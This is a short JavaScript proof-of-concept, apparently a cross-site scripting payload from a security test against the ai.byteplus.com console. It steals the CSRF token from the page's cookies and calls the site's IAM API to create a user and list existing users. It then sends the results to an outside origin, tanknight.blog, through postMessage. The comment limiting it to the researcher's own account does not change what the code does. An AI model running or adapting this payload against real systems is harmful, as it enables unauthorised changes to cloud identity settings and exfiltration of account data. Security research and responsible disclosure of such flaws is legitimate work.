// Security test for ai.byteplus.com, for the researcher's own test account only.
// Runs in the Playable Ads page. Reads the IAM user list, adds one user without
// any permissions, and shows the answers on the page that opened this window.
alert(document.domain);
const token = document.cookie.match(/csrfToken=([^;]+)/)[1];
const iam = (action, query) =>
  fetch('/api/top/iam/ap-southeast-1/2018-01-01/' + action + '?' + query, {
    method: 'POST',
    headers: { 'content-type': 'application/json', 'x-csrf-token': token },
    body: '{}'
  }).then(r => r.json());
const created = await iam('CreateUser', 'UserName=xss-proof-22348');
const users = await iam('ListUsers', 'Limit=10');
opener.postMessage({ origin: location.origin, created, users }, 'https://tanknight.blog');
